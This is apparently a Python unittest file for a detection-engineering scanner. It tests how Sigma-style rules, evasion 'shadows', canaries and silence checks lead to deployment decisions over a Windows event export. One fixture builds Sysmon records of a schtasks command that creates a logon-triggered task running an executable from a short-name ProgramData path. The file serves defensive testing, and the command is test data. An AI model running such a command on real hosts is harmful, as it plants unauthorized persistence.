            (folder / "plain.yml").write_text(PLAIN, encoding="utf-8")
            (folder / "dns.yml").write_text("title: DNS\nlogsource: {product: windows, category: dns_query}\n"
                                            "detection:\n  s: {QueryName|endswith: .example}\n  condition: s\n", encoding="utf-8")
            out = tool("scan", "--sample", "--rules", str(folder), "--only", "certify,evidence,silence", "--quiet", "--json", str(data))
            doc = json.loads(data.read_text(encoding="utf-8"))
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        yours = {r["detection"]: r for r in doc["decisions"] if r.get("yours")}
        self.assertEqual(sorted(yours), ["dns.yml", "logon", "plain"])
        logon = yours["logon"]
        self.assertEqual((logon["decision"], logon["decided_by"]), ("deploy silent", "evidence"))
        self.assertIn("alerts in the export", logon["why"])
        self.assertEqual(sorted(logon["says"]), ["certify", "evidence", "silence", "the export"])
        self.assertIn("fired on", logon["says"]["silence"])
        self.assertEqual(yours["plain"]["decided_by"], "certify")
        self.assertIn("the export was not read through it: the engine routes no record to its log source 'dns_query'", yours["dns.yml"]["why"])
        self.assertEqual([u["detection"] for u in doc["yours"]["not_read"]], ["dns"])
        self.assertTrue(any(line.startswith("dns (yours): the engine routes no record") for line in doc["not_read"]))
        theirs = [r for r in doc["decisions"] if not r.get("yours")]
        self.assertEqual(len(theirs), 40)

    def test_the_shadows_of_your_own_rules_are_replayed_on_the_export(self):
        own = ROOT / "samples" / "own"
        with tempfile.TemporaryDirectory() as tmp:
            data = Path(tmp) / "scan.json"
            out = tool("scan", str(own / "run-export.jsonl"), "--rules", str(own / "schtasks_cmd.yml"), "--only", "certify,shadow", "--quiet",
                       "--json", str(data))
            doc = json.loads(data.read_text(encoding="utf-8"))
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        part = next(t for t in doc["techniques"] if t["technique"] == "shadow")
        mine = {x["shadow"]: x for x in part["result"]["own"]}
        self.assertEqual({name: (x["hits"], x["canary_hits"]) for name, x in mine.items()},
                         {"schtasks_cmd.quotes_inside_words": (1, 0), "schtasks_cmd.blanks_between_words": (0, 0)})
        self.assertIn("your own: 2 shadows for the spellings that slip past 1 rule · 1 hit", part["headline"])
        self.assertTrue(any("schtasks_cmd.quotes_inside_words (a shadow of your own rule) fired 1 time" in line for line in part["findings"]))
        row = next(r for r in doc["decisions"] if r.get("yours"))
        self.assertEqual((row["detection"], row["decision"], row["decided_by"]), ("schtasks_cmd", "fix first", "certify"))
        self.assertEqual(row["says"]["shadow"], "`quotes_inside_words` fired 1 time: a way past it was used")
        self.assertIn("your own rules: read by certify, shadow", doc["not_read"])
        plain = next(t for t in self.scanned("--sample", "--only", "certify,shadow")[1]["techniques"] if t["technique"] == "shadow")
        self.assertNotIn("own", plain["result"])
        self.assertNotIn("your own", plain["headline"])

    def test_without_rules_certify_reads_the_library_and_says_none_was_given(self):
        out, doc = self.scanned("--sample", "--only", "certify")
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        self.assertTrue(any(line.startswith("certify: no rule of your own") for line in doc["not_read"]))
        library = doc["techniques"][0]["result"]["library"]
        self.assertTrue(all(set(x["closed"]) | set(x["open"]) == set(x["gaps"]) for x in library))
        self.assertEqual(tool("scan", "--sample", "--rules", "no-such-folder").returncode, 2)

    def test_a_missing_file_and_an_unknown_technique_are_refused(self):
        self.assertEqual(tool("scan", "no-such-export.jsonl").returncode, 2)
        self.assertEqual(tool("scan", "--sample", "--only", "nosuch").returncode, 2)
        self.assertEqual(tool("scan", "--sample", "--skip", ",".join(scan.TECHNIQUES)).returncode, 2)

    def test_an_empty_export_is_refused(self):
        with tempfile.TemporaryDirectory() as tmp:
            empty = Path(tmp) / "empty.jsonl"
            empty.write_text("\n", encoding="utf-8")
            out = tool("scan", str(empty), "--quiet")
        self.assertEqual(out.returncode, 2)
        self.assertIn("holds no record", out.stderr)

    def test_a_technique_that_cannot_finish_is_named_and_the_others_still_answer(self):
        with tempfile.TemporaryDirectory() as tmp:
            undated = Path(tmp) / "undated.jsonl"
            undated.write_text('{"EventID": 1, "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe"}\n', encoding="utf-8")
            out = tool("scan", str(undated), "--only", "evidence,silence", "--quiet")
        self.assertEqual(out.returncode, 1, out.stdout + out.stderr)
        self.assertIn("did not finish", out.stdout)
        self.assertIn("ready", out.stdout)
        self.assertIn("resting on the export, evidence\n", out.stdout)

    def test_the_headline_counts_what_the_result_holds(self):
        rows = {"rows": [{"verdict": "READY"}, {"verdict": "BLIND"}, {"verdict": "BLIND"}]}
        self.assertEqual(scan.headline("doctor", rows), "1 ready · 0 degraded · 0 quiet · 2 blind")


class TheScanWhole(unittest.TestCase):
    """Every technique on the sample day: what each is handed by the one before it."""

    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        data = Path(cls.tmp.name) / "scan.json"
        cls.out = tool("scan", "--sample", "--quiet", "--json", str(data))
        cls.doc = json.loads(data.read_text(encoding="utf-8")) if data.is_file() else {}
        cls.by = {t["technique"]: t for t in cls.doc.get("techniques", [])}

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def test_all_that_the_inputs_allow_run_in_the_order_each_feeds_the_next(self):
        self.assertEqual(self.out.returncode, 0, self.out.stdout + self.out.stderr)
        self.assertEqual(list(self.by), [t for t in scan.TECHNIQUES if t != "health"])
        for name, takes in scan.TAKES.items():
            for earlier in takes:
                self.assertLess(scan.TECHNIQUES.index(earlier), scan.TECHNIQUES.index(name), f"{name} takes from {earlier}")

    def test_each_technique_names_what_it_was_handed(self):
        for name, takes in scan.TAKES.items():
            if name not in self.by:
                continue
            given = [line.split(":")[0] for line in self.by[name]["took"]]
            self.assertEqual(given, [t for t in takes if t in self.by], name)

    def test_blindpath_is_handed_the_shadows_and_says_what_the_walk_becomes_with_them(self):
        part = self.by["blindpath"]
        handed = next(line for line in part["took"] if line.startswith("shadow:"))
        d = part["result"]["shadows"]
        self.assertIn(f"its {d['rules']} rules walked beside the library's catch", handed)
        self.assertLessEqual(d["counts"]["unseen"], part["result"]["counts"]["unseen"])
        self.assertIn("with the shadows deployed:", part["headline"])
        self.assertFalse(d["change"]["worse"])
        self.assertNotIn("shadow_rules", part["result"], "the answer itself stays the walk through the rules alone")

    def test_blindpath_walks_what_silence_judged_and_infer_reads_both(self):
        silence, blindpath, infer = (self.by[n]["result"] for n in ("silence", "blindpath", "infer"))
        self.assertEqual(blindpath["window"], silence["window"])
        self.assertEqual(blindpath["records"], silence["records"])
        self.assertEqual(infer["counts"]["alerts"] + infer["counts"]["canary_alerts"], len(silence["alerts"]))

    def test_shadow_replays_the_rules_that_close_certifys_gaps(self):
        closing = {f"{x['detection']}.{name}" for x in self.by["certify"]["result"]["library"] for name in x["closed"].values()}
        self.assertEqual({x["shadow"] for x in self.by["shadow"]["result"]["shadows"]}, closing)

    def test_a_decoy_is_read_as_blindpath_reads_its_tripwire(self):
        wires = {t["detection"]: t["state"] for t in self.by["blindpath"]["result"]["tripwires"]}
        for x in self.by["deceive"]["result"]["decoys"]:
            self.assertEqual(x["state"], wires[x["detection"]], x["decoy"])

    def test_the_decisions_rest_on_every_technique_that_ran(self):
        self.assertEqual(self.doc["rests_on"], list(self.by))
        row = next(r for r in self.doc["decisions"] if r["detection"] == "T1059.001_powershell_encoded_command")
        self.assertEqual(set(row["says"]), {scan.EXPORT, "certify", "shadow", "evidence", "silence", "blindpath", "infer"})
        self.assertIn("walked past", row["says"]["blindpath"])


class WhatMovesADecision(unittest.TestCase):
    """The rule of the scan's decision, on answers written by hand."""

    SEEN = ({"detection": "T0000_a", "verdict": "READY", "issues": [], "fixes": [], "events": 9, "logsource": "process_creation"},)

    def scan_of(self, **found):
        from types import SimpleNamespace
        return SimpleNamespace(found=found, seen=list(self.SEEN), args=SimpleNamespace(proved=None))

    def silence(self, attested, fired=0, reason="no_stretch"):
        pairs = [{"detection": "T0000_a", "host": "h1", "verdict": "attested" if attested else "unattested",
                  "reason": None if attested else reason, "why": "nothing shows the sensor was set to write one"}]
        return {"pairs": pairs, "detections": {"T0000_a": {"hosts": 1, "attested": attested, "fired": fired,
                                                           "unattested": 1 - attested - fired, "why": "w"}}}

    def test_the_export_alone_decides_when_nothing_else_is_chosen(self):
        row = scan.decisions(self.scan_of(), [])[0]
        self.assertEqual((row["decision"], row["decided_by"]), ("deploy", scan.EXPORT))

    def test_a_quiet_that_is_evidence_nowhere_is_proved_first(self):
        row = scan.decisions(self.scan_of(silence=self.silence(0)), ["silence"])[0]
        self.assertEqual((row["decision"], row["decided_by"]), ("prove first", "silence"))

    def test_a_record_the_rule_cannot_read_is_fixed_first(self):
        row = scan.decisions(self.scan_of(silence=self.silence(0, reason="blind")), ["silence"])[0]
        self.assertEqual((row["decision"], row["decided_by"]), ("fix first", "silence"))

    def test_a_quiet_attested_on_a_host_leaves_the_decision_and_says_where(self):
        row = scan.decisions(self.scan_of(silence=self.silence(1)), ["silence"])[0]
        self.assertEqual((row["decision"], row["decided_by"]), ("deploy", scan.EXPORT))
        self.assertEqual(row["says"]["silence"], "quiet attested on 1 of 1 host")

    def test_a_shadow_that_fired_is_said_and_does_not_hold_the_rule_back(self):
        shadow = {"shadows": [{"shadow": "T0000_a.quoted", "detection": "T0000_a", "hits": 2, "canary_hits": 0, "samples": []}]}
        row = scan.decisions(self.scan_of(shadow=shadow), ["shadow"])[0]
        self.assertEqual(row["decision"], "deploy")
        self.assertIn("`quoted` fired 2 times", row["says"]["shadow"])

    def test_a_shadow_s_hits_in_its_promoted_part_are_named_as_alerts(self):
        shadow = {"shadows": [{"shadow": "T0000_a.short", "detection": "T0000_a", "hits": 3, "canary_hits": 0, "samples": [],
                               "promoted_hits": 1}]}
        row = scan.decisions(self.scan_of(shadow=shadow), ["shadow"])[0]
        self.assertIn("`short` fired 3 times (1 in its promoted part, an alert)", row["says"]["shadow"])

    def test_the_scan_counts_the_hits_a_promoted_part_raises(self):
        from types import SimpleNamespace
        cmd = "schtasks.exe /create /tn Upd /tr {} /sc onlogon"
        events = [{"EventID": 1, "Channel": "Microsoft-Windows-Sysmon/Operational", "Computer": "h1",
                   "Image": "C:\\Windows\\System32\\schtasks.exe", "CommandLine": cmd.format(path)}
                  for path in ("C:\\PROGRA~3\\u\\u.exe", "C:\\PROGRA~1\\Vendor\\a.exe", "C:\\PROGRA~3\\rasd-canary-0123456789ab\\u.exe")]
        import shadow as shadow_tool
        lib = shadow_tool.load("T1053.005_schtasks")
        got = scan.run_shadow(SimpleNamespace(events=events, library=lib, args=SimpleNamespace(rules=None)))
        row = next(x for x in got["shadows"] if x["shadow"].endswith(".short_name_in_the_path"))
        self.assertEqual((row["hits"], row["canary_hits"], row["promoted_hits"]), (2, 1, 1))
        self.assertTrue(all("promoted_hits" not in x for x in got["shadows"] if x is not row), "only a shadow with a part counts one")

    def test_health_alone_can_ask_for_a_fix(self):
        health = {"detections": [{"detection": "T0000_a", "verdict": "blind", "findings": [{"text": "every host is silent"}]}]}
        row = scan.decisions(self.scan_of(health=health), ["health"])[0]
        self.assertEqual((row["decision"], row["decided_by"]), ("fix first", "health"))
        self.assertIn("every host is silent", row["why"])

    def test_the_most_cautious_of_the_chosen_wins_and_is_named(self):
        health = {"detections": [{"detection": "T0000_a", "verdict": "degraded", "findings": []}]}
        row = scan.decisions(self.scan_of(health=health, silence=self.silence(0)), ["health", "silence"])[0]
        self.assertEqual((row["decision"], row["decided_by"]), ("fix first", "health"))
        self.assertEqual(set(row["says"]), {scan.EXPORT, "health", "silence"})


if __name__ == "__main__":
    unittest.main()
